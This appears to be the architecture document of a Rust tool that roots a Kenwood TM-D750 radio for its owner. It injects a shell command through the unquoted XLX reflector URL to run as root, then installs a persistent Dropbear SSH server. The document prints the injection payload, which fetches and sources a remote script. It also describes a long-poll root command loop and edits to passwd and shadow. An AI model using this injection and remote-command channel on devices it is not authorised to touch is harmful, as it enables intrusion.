# Architecture

This document describes the modules, the install state machine, the HTTP
protocol, the p19 layout, the Dropbear bundle, and the test structure of
`tmd750-linux`.

The tool gives a Kenwood TM-D750 owner persistent root SSH access to the
panel's Linux system. It uses the radio's XLX reflector hosts URL downloader
as a root command channel, writes a Dropbear runtime and configuration to the
persistent `/etc` overlay (p19), and restores the original URL when done.

## Modules

`src/lib.rs` is the library facade; `src/main.rs` is the CLI entry point. Each
module owns one responsibility:

| Module | Responsibility |
| --- | --- |
| `cli.rs` | `clap` command and option definitions for `install`, `status`, `uninstall`, `restore-url`, and `config`, plus the global `--config` and `-v`/`--verbose` options. |
| `config.rs` | `Config`, `ConfigOverrides`, `ResolvedConfig`, and `HostKeyMode`. Loads TOML, applies overrides, resolves defaults and paths, and serializes `to_toml`. |
| `error.rs` | `Error` and `Result`. `Error` is `#[non_exhaustive]`. A failed call to the radio keeps the message of `kenwood-tmd750`, which says what was written and what to do. |
| `plan.rs` | `Plan`: the settings and the Wi-Fi network that an install changes, and what blocks it. |
| `radio.rs` | What the installer does with the radio: `find`, `check`, `prepare`, `restore`, and `read_url`, with at most one programming session each. All but `find` take a radio on any `ControlHost`, so the emulator tests make the same calls. |
| `url.rs` | Payload construction (`build_payload`) and recognition (`is_payload`), and `UrlSlot`, the profile and the number of a stored URL. |
| `server.rs` | `RadioServer`: local HTTP server (`start`, `base_url`), endpoint handlers, peer IP capture (`radio_ip`), command queue, long-poll, verbose request logging (`set_verbose`, `request_log`), and `wait_for_radio`, `send_command`, `set_file`, `quit`, `shutdown`. |
| `shell.rs` | `CommandResult`, the `/p` command-loop script (`command_script`), exit-marker parsing (`parse_exit_marker`), and command execution over the server (`run`, `run_checked`). |
| `bundle.rs` | Embedded Dropbear bundle (`include_bytes!`), `FILES`, `SYMLINKS`, `MANIFEST`, `verify`, `file`, `checksums`, and `manifest`. |
| `overlay.rs` | p19 paths and constants, the Dropbear unit, the WPA drop-in, `armhf.conf`, `edit_passwd`, `root_home`, `guard_head_profile`, `authorized_keys`, and `backup_dir`. |
| `key.rs` | `SshKey` loading and ed25519 generation with the `ssh-key` crate. Never overwrites an existing key. |
| `ssh.rs` | `SshTarget`, `ssh_command`, `ssh_command_line`, `verify`, `reboot`, `boot_id`, `dropbear_pid`, `host_key_fingerprint`, `wait_for_ssh`, `default_ipv4`, `find_ips_by_mac`, `find_ip_by_mac`, `parse_arp`, `normalize_mac`, and `shell_quote`. |
| `state.rs` | `State`, `RadioRecord`, `UrlRecord`, `timestamp`, `backup_stamp`, `ensure_dir`, `backups_dir`, state load/save/validation, and the `State::begin` and `clear_install_fields` methods. |
| `install.rs` | Orchestration: `install`, `check`, `status`, `uninstall`, `restore_url`, the panel profile guard step, their report types, `REBOOT_TIMEOUT`, and the reboot verification helpers (`reboot_timeout`, `reboot_changed`). |

The `kenwood` submodule is pinned at commit
`53406db529f73dcc41e872519683f5dbc8654e74` and supplies the crates for the
radio: `kenwood-tmd750` (the radio on USB, its settings and Wi-Fi networks,
backups), `tmd750-panel` (panel paths, units and profile guard), `cli-console`
(output and exit codes), and for tests `tmd750-emu` and `tmd750-fw`. Where the
radio keeps a setting, which values it takes, how a session runs, and when the
radio is ready again is the library's business; the installer holds no memory
address.

## Install state machine

`install` runs these phases in order:

```text
Preflight
  -> PrepareRadio
  -> WaitForRadio
  -> CommandChannel
  -> InstallOverlay
  -> VerifySsh
  -> RestoreUrl
  -> VerifyReboot
  -> Done
```

- **Preflight.** What needs no radio: check the bundle, load existing state,
  select the laptop LAN IPv4 address, load or generate the SSH key, bind the
  HTTP server, and build and length-check the payload. Then find the radio on
  USB (`TmD750::find`, preferring the main unit; `--port` overrides) and wait
  until it answers.
- **PrepareRadio.** `radio::prepare` makes one call of
  `TmD750::change_memory_with`. The library enters programming mode, reads the
  settings and the Wi-Fi networks, and hands them to a closure while the radio
  waits. The closure makes the `Plan`; a blocker ends the session with nothing
  written. Otherwise it stores the networks, the settings, and the payload in
  that copy of the memory, and saves the state with the original URL. Then the
  library saves what it read as a `.d750` backup, writes the changed pages,
  verifies them, and ends the session. The radio starts again. If the call fails
  before anything was written, the earlier state file comes back.
- **WaitForRadio.** The server records the peer address of the first `/x` or
  `/p` request as the radio IP. The wait is bounded by `timeout_seconds`
  (default 120). On timeout the installer attempts a best-effort URL restore,
  keeps the state and backups, and reports the state and backup paths.
- **CommandChannel.** The radio fetches `/p` and runs the command loop. The
  installer sends one command at a time and waits for `/out` with an exit
  marker.
- **InstallOverlay.** Verify root, the `wget` post mode (`--post-file` or
  `--post-data`), the `/etc` overlay (`upperdir=/mnt/upper`), and free space,
  and record the WLAN MAC and system version. Back up existing p19 files
  (including the wants symlink) under
  `/etc/dropbear.backup-<timestamp>-<pid>-<counter>/` on the radio, verify
  each copy, and record that path in the state. Download the bundle through
  temporary files, set modes, create symlinks, verify SHA-256 against the
  manifest, and check `dropbear -V` and `ld-linux-armhf.so.3 --list`. Write the
  public key, edit `/etc/passwd` root's home to `/etc/dropbear/home`, copy
  `/etc/shadow` and `/etc/ld.so.cache` only if p19 has none, write the unit,
  wants symlink, drop-in, and `armhf.conf`. Reload systemd, stop
  `dropbear.service`, kill any remaining `dropbear` process, start
  `dropbear.service`, and check `is-active`, the host key, and the `MainPID`
  process. Stopping the service and killing a stray process ensures a changed
  port or host key takes effect. With `--host-key generate`, remove an existing
  bundled host key (a unique generated key is preserved); with
  `--host-key bundle`, overwrite it with the bundled key. The installer also
  wraps the `ex5240-Head_main` launch in `/etc/profile.d/ex5240-head.sh` in a
  running-instance check, verifies the script with `sh -n`, and reads it back.
  The state is saved after each mutating step.
- **VerifySsh.** Remove the dedicated `known_hosts` file, wait for SSH on the
  radio IP and optional `--radio-ip`, run
  `ssh -i <key> root@<host> 'id; uname -a'` and expect `uid=0(root)`, record the
  verified IPv4 address in the state, capture the host key fingerprint, and
  send `__quit__` to end the command loop.
- **RestoreUrl.** `radio::restore` writes the original URL to the profile and
  the number that the state names, in one programming session with a backup of
  its own, and drops the payload from the state. Skipped when `restore_url` is
  false or `--keep-url` is set.
- **VerifyReboot.** Unless `verify_reboot` is false or `--no-reboot` is set,
  wait for SSH on the verified target, read the Dropbear main PID with
  `systemctl show -p MainPID --value dropbear.service`, run `systemctl reboot`,
  and wait for SSH on the pre-reboot host, the radio IP from the HTTP request,
  the ARP table by the radio's WLAN MAC (refreshed on each pass), `--radio-ip`,
  and mDNS `stm32mp1-ex5240.local`. The wait lasts at least `REBOOT_TIMEOUT`
  (600 seconds, 10 minutes), or longer when `timeout_seconds` is larger. Accept
  a changed Dropbear main PID or an observed down and up transition; when the
  pre-reboot PID cannot be read, require the down and up transition. If SSH is
  not ready before the reboot, the installer logs the condition and reboots
  anyway. A reported reboot-command error is logged and the wait continues.
  `QuickBoot` resume preserves the kernel boot ID and uptime but resets PIDs,
  so the Dropbear main PID is the restart marker. The radio's `QuickBoot`
  shutdown does not happen every time and may leave the radio off; the
  installer tells the user to wait for the microphone LEDs to turn off and then
  press power. After SSH returns, verify `id; uname -a` contains
  `uid=0(root)`. The verified address is used for the state, summary,
  `InstallReport`, and printed SSH command. A state-save failure after a
  successful reboot is a warning.

Failure handling:

- Any failure after PrepareRadio attempts a best-effort URL restore. The
  state is saved after each mutating step.
- When PrepareRadio itself fails after a write, the radio is left alone, and the
  installer names `restore-url`.
- The state and backups are kept; the error and the state and backup paths are
  printed.
- Rerunning `install` is idempotent: it restarts Dropbear, updates the bundle,
  key, unit, and drop-in, refreshes the `known_hosts` entry, keeps the existing
  state and backups, and never overwrites the private key. For `status` and
  `uninstall`, an explicit `--radio-ip` takes precedence over the recorded
  state IP; `install` also tries it as an SSH candidate.
- `restore-url` is the RestoreUrl phase alone. When the state names no payload,
  it says so and does not look for the radio.
- `status` finds the radio, says whether the original URL is back, checks the
  key, tries SSH, and reports the Dropbear service state (`active`, `inactive`,
  `failed`, `activating`, and so on) when reachable. It reads the radio's memory
  only when the state names a payload. It uses the recorded key path and SSH
  port unless overridden, falls back to the ARP table by the recorded MAC when
  no IP is known, and exits 0 only when the radio is found and SSH succeeds.
- `uninstall` removes the installed files, unit, drop-in, and wants link
  (restoring a prior wants link from the p19 backup), restores `/etc/passwd`
  from the backup, removes `/etc/shadow` and `/etc/ld.so.cache` if the install
  added them (otherwise restores them from the p19 backup), and stops Dropbear
  last with `systemctl --no-block stop`. It saves the cleanup state, removes the
  dedicated `known_hosts` file when SSH cleanup succeeds, restores the URL when
  the state names a payload, and prints the removed paths and passwd result. It
  finds the radio on USB first, but only when the URL has to be restored. The
  private key stays.

## Programming sessions

The radio starts again after every session, and it can stop answering during one
while WLAN is on. So a command starts no session that it does not need:

| Command | Sessions |
| --- | --- |
| `install` | 2; 1 with `--keep-url` |
| `install --check` | 1 |
| `restore-url`, `uninstall`, `status` | 1 when the state names a payload, else 0 |

## URL payload

`UrlSlot` names one of the twelve reflector hosts URLs that the radio stores:
URL 1 or 2 of one of its six profiles. `UrlSlot::in_use` gives the one that the
main unit hands to the panel: the number that `ReflectorHostsUrlSelect` holds in
the profile in use. The installer changes this one only. The radio's memory has
URLs of three other host lists behind it (`0x51a00`, `0x51b00`, and `0x51c00`),
which look the same; the main unit does not hand them to the panel, so a payload
there does nothing. Both were tried with the main unit's firmware 1.02 and 1.03
in the emulator, with URL 1 of PM Off and URL 2 of PM1 in use.

The original URL in the state is what the radio held before the install. When
the radio holds a payload already, it is the original URL of the state file for
the same slot, or else the factory URL of the library.

The payload is:

```text
'<probe-url>';wget -qO /tmp/p http://<laptop-ip>:<port>/p;. /tmp/p
```

The probe URL must start with `http://` or `https://` and is shell-quoted with
single quotes, with embedded apostrophes escaped. The default probe URL is
`http://<laptop-ip>:<http-port>/x`, served by the tool. `--probe-url` supplies
a short trusted HTTPS URL when needed. The payload must be at most 96 printable
ASCII bytes including the quotes. The library stores such a text only with
`Change::allow_shell_commands`.

The radio's panel program `ex5240-Head_main` passes the URL to `curl` unquoted,
and `ircddbgatewayd` runs as root and builds `wget -q -O <temp> <URL>` through
`wxShell` (`/bin/sh -c`) with the URL unquoted. The `;` chain runs the second
`wget` and sources `/p`.

## HTTP protocol and endpoints

The installer binds `0.0.0.0:0` by default (`http_port = 0`, ephemeral) or the
configured port. Endpoints:

| Endpoint | Method | Purpose |
| --- | --- | --- |
| `/x` | GET | 200, minimal valid XLX host file, for example `XLX001,127.0.0.1\n`; first URL in the payload |
| `/p` | GET | 200, the command loop script with the base URL embedded |
| `/cmd` | GET | Long-poll (up to 20 seconds); next command, `__quit__` after quit or shutdown, or an empty body on timeout |
| `/out` | POST | Command output and exit marker; completes the pending command |
| `/bundle/<path>` | GET | Embedded bundle files (Dropbear, libraries, host key) |
| `/bundle/SHA256SUMS` | GET | Bundle checksums, including the host key in bundle mode |
| `/authorized_keys` | GET | The generated public key |
| `/files/<name>` | GET | Generated unit, drop-in, passwd, `armhf.conf`, and `SHA256SUMS` |
| `/manifest.json` | GET | Bundle manifest with sizes, SHA-256, modes, licenses, and the Dropbear version |

The `/p` script runs in the foreground of the shell `wxShell` spawned, so
`ircddbgatewayd` waits until the installer sends `__quit__`. The loop is
bounded to 300 iterations, runs in a private temporary directory with
`umask 077`, and uses `--post-file` when supported or `--post-data` otherwise.
Each command's output is appended with `__exit__=<status>` and posted to
`/out`. The server keeps the last 1 MiB of `/out`, preserving the trailing
exit marker, and ignores output when no command is in flight. The `/cmd`
long-poll returns an empty body when no command is queued; the script skips
empty responses and sleeps. The server records the peer address of the first
`/x` or `/p` request as the radio's IP. Shutdown joins request threads with a
bounded timeout so a stalled client cannot block it.

## p19 layout

p19 (`work2`, 50 MiB ext4, mounted at `/mnt`, overlay upperdir `/mnt/upper`)
is not written by the v1.03 updater. On the radio, the installer writes only p19
and settings of the main unit. The p19 layout:

| Path on `/etc` (p19 upper) | Mode | Purpose |
| --- | --- | --- |
| `/etc/dropbear/dropbear` | 755 | Dropbear 2022.83 server |
| `/etc/dropbear/lib/libcrypt.so.1` | 644 | libxcrypt 4.4.33 |
| `/etc/dropbear/lib/libtomcrypt.so.1.0.1` | 644 | libtomcrypt 1.18.2 |
| `/etc/dropbear/lib/libtommath.so.1.2.0` | 644 | libtommath 1.2.0 |
| `/etc/dropbear/lib/libgmp.so.10.4.1` | 644 | GMP 6.2.1 (330,620 bytes) |
| `/etc/dropbear/lib/libz.so.1.3.2` | 755 | zlib 1.3.2 |
| `/etc/dropbear/lib/libc.so.6` | 755 | glibc 2.37 |
| `/etc/dropbear/lib/ld-linux-armhf.so.3` | 755 | glibc 2.37 loader |
| `/etc/dropbear/lib/libtomcrypt.so.1` | symlink | -> `libtomcrypt.so.1.0.1` |
| `/etc/dropbear/lib/libtommath.so.1` | symlink | -> `libtommath.so.1.2.0` |
| `/etc/dropbear/lib/libgmp.so.10` | symlink | -> `libgmp.so.10.4.1` |
| `/etc/dropbear/lib/libz.so.1` | symlink | -> `libz.so.1.3.2` |
| `/etc/dropbear/home/.ssh/authorized_keys` | 600 | root's working key path |
| `/etc/dropbear/authorized_keys` | 600 | parity with the verified p19 |
| `/etc/dropbear/dropbear_ed25519_host_key` | 600 | generated by `dropbear -R` if missing, or the bundled key in bundle mode |
| `/etc/passwd` | 644 | root's home changed to `/etc/dropbear/home` |
| `/etc/profile.d/ex5240-head.sh` | 755 | `ex5240-Head_main` launch guarded against a second instance |
| `/etc/shadow` | 400 | p19 copy persists; an existing one is left alone |
| `/etc/systemd/system/dropbear.service` | 644 | unit |
| `/etc/systemd/system/multi-user.target.wants/dropbear.service` | symlink | -> `/etc/systemd/system/dropbear.service` |
| `/etc/systemd/system/wpa_supplicant@wlan0.service.d/10-dropbear.conf` | 644 | starts Dropbear after the panel's WLAN restart |
| `/etc/ld.so.conf.d/armhf.conf` | 644 | parity; `LD_LIBRARY_PATH` is the mechanism |
| `/etc/ld.so.cache` | 644 | parity; optional |

Unit (`/etc/systemd/system/dropbear.service`):

```ini
[Unit]
Description=Dropbear SSH server
After=network.target

[Service]
Environment=LD_LIBRARY_PATH=/etc/dropbear/lib
ExecStart=/etc/dropbear/dropbear -F -R -p 22
Restart=always
KillMode=process

[Install]
WantedBy=multi-user.target
```

Drop-in (`/etc/systemd/system/wpa_supplicant@wlan0.service.d/10-dropbear.conf`,
113 bytes):

```ini
[Service]
ExecStartPost=/bin/systemctl start dropbear.service
ExecStopPost=/bin/systemctl start dropbear.service
```

Systemd reads units before the panel program mounts p19 on `/etc`, so the p19
unit is not seen at boot. The panel program then calls `systemctl restart
wpa_supplicant@wlan0.service`; the drop-in is loaded from p19 at that point
and starts `dropbear.service`, which systemd loads on demand from p19. The
live WLAN unit fails without its config, so `ExecStopPost` is the path that
starts Dropbear; the kenwood `panel_update` test covers both paths.

Root's home: the p6 Dropbear 2022.83 reads `%s/.ssh/authorized_keys`, and both
p6 and v1.03 `/etc/passwd` map root to `/home/root`. The working key is
therefore `/home/root/.ssh/authorized_keys` on p6, which the v1.03 update
replaces. The p19 `/etc/passwd` overrides root's home to `/etc/dropbear/home`,
and the key lives at `/etc/dropbear/home/.ssh/authorized_keys` on p19. The
`/etc/dropbear/authorized_keys` copy is not read for root; it is written for
parity.

The default unit uses `-p 22`; `--ssh-port` changes the port, and a reinstall
restarts Dropbear so the configured port takes effect. `KillMode=process` keeps
stopping or restarting the service from killing active SSH sessions.
`dropbear -R` generates a host key if missing. The bundle carries a host key
for the kenwood `panel_update` test; with `host_key = "generate"` (default) the
installer removes an existing bundled host key before first start so each radio
gets a unique key, and preserves a unique generated key across reinstalls. With
`host_key = "bundle"` it overwrites the host key with the bundle key. The
state records the host key fingerprint, the installer prints it, and the
dedicated `known_hosts` entry is refreshed when the key changes.

## Bundle

`bundle/` mirrors `/etc/dropbear` and is embedded with `include_bytes!`, so a
release binary is self-contained. `bundle/manifest.json` records names, sizes,
modes, SHA-256 digests, licenses, and the Dropbear version; `bundle/LICENSES/`
carries the license texts. `bundle::verify()` checks the embedded files against
the manifest at startup and in tests.

| File | Bytes | SHA-256 |
| --- | ---: | --- |
| `dropbear` | 104,904 | `57a1fb24fa27088e1b0c0f130be492dc097a6fca971af47da008262b1d18ca3e` |
| `lib/libcrypt.so.1` | 198,056 | `c90919c4a3baa26c810c09e2a04004d90876094cabc775791281b0b3ac52d595` |
| `lib/libtomcrypt.so.1.0.1` | 722,244 | `ed678429d95312fc47552f10631ebae0acfe96d9e21fa596df3c9dc220cb9ad1` |
| `lib/libtommath.so.1.2.0` | 66,952 | `2f7ddb22d2da48296705ddffcb37c7757eef117eb92f5d04fe03e21a8aa62ea4` |
| `lib/libgmp.so.10.4.1` | 330,620 | `a0785237d16abdb15de0787553376c9108fc539dd12b98d2f976dba25b7334dc` |
| `lib/libz.so.1.3.2` | 63,116 | `d6b45b365ae099ee936c90386c7a15cc053b9cd7e02224970f7de6f137f4e87c` |
| `lib/libc.so.6` | 1,050,188 | `c52099747874aaf2215df41680b4ee368c07d6eb83fef65e72bec08a5dfed1e6` |
| `lib/ld-linux-armhf.so.3` | 118,216 | `e0198650dc3d2da44a6c10a8feef97ea333c9aea6fca6031c8fd53fee7fc7be4` |

Symlinks: `lib/libtomcrypt.so.1`, `lib/libtommath.so.1`, `lib/libgmp.so.10`,
`lib/libz.so.1`. The bundle also carries `dropbear_ed25519_host_key` for the
kenwood test. The runtime files are third-party open-source software (Debian
armhf Dropbear 2022.83, libxcrypt 4.4.33, libtomcrypt 1.18.2, libtommath 1.2.0,
GMP 6.2.1, zlib 1.3.2, glibc 2.37). The repository contains no Kenwood firmware
image and no firmware key.

## State and backups

`State` (version 2) is stored as JSON in the state directory:

- `installed_at`, `radio` (`RadioRecord`: model, firmware, radio type, IP,
  MAC), `key_path`, `ssh_port`, `public_key`,
- `url` (`UrlRecord`): `profile` and `number` say where the radio keeps the URL,
  `original` is the URL from before the install, and `payload` is the temporary
  one, `null` once the original is back,
- `other_lists_backup`, `backup_files`, `installed_files`, `p19_backup_dir`,
  `original_passwd`, `added_files`, `host_key_fingerprint`.

`State::path` resolves the state file under the state directory;
`State::save` validates and writes it through a unique temporary file with
mode 600 on Unix; `State::load` checks the version before the full shape and
validates the loaded fields. It reads a file of version 1 as URL 1 of PM Off.
The state directory is created with mode 700 on Unix. The state is saved after
each mutating install step. `state::timestamp` produces a filename-safe UTC
timestamp; `state::backup_stamp` adds the process ID and a counter so concurrent
or same-second runs do not share a backup name. The state directory holds
`state.json` and the dedicated `known_hosts` used by SSH verification; the
`backups/` subdirectory holds the `.d750` backups. The p19 file backups live
only on the radio under `/etc/dropbear.backup-<timestamp>-<pid>-<counter>/`;
the state records that path in `p19_backup_dir`.

## Tests

- Unit tests live beside the modules in `src/` (`bundle`, `cli`, `config`,
  `error`, `install`, `key`, `main`, `overlay`, `plan`, `radio`, `server`,
  `shell`, `ssh`, `state`, `url`).
- Integration tests in `tests/`: `cli.rs` (command line, config commands, help,
  exit codes, no radio when the URL is back), `url.rs` (payload), `overlay.rs`
  (passwd edit, panel profile guard, unit, drop-in, paths, modes), `server.rs`
  (HTTP endpoints, command queue, and shell helpers), `emulator.rs`
  (`#[ignore]`, `check`, `prepare`, `restore`, and `read_url` with the main
  unit's firmware 1.02 and 1.03), and `systemd.rs` (`#[ignore]`, p19 overlay
  from the repository bundle and the v1.03 root filesystem check). The full
  v1.03 systemd, Dropbear and SSH boot is the kenwood `panel_update` test.
- The kenwood `panel_update` test boots v1.03 systemd with a p19 upper tree,
  starts Dropbear through the WLAN restart, and verifies a real SSH key login.
  It accepts `TMD750_V102_RELEASE`, `TMD750_V103_ZIP`,
  `TMD750_DROPBEAR_BUNDLE`, `TMD750_P19_IMAGE`, and `TMD750_SSH_KEY`. The
  repository's `bundle/` mirrors `/etc/dropbear` so the test can consume it
  directly.

See `docs/testing.md` for commands, environment variables, and the live
verification checklist.
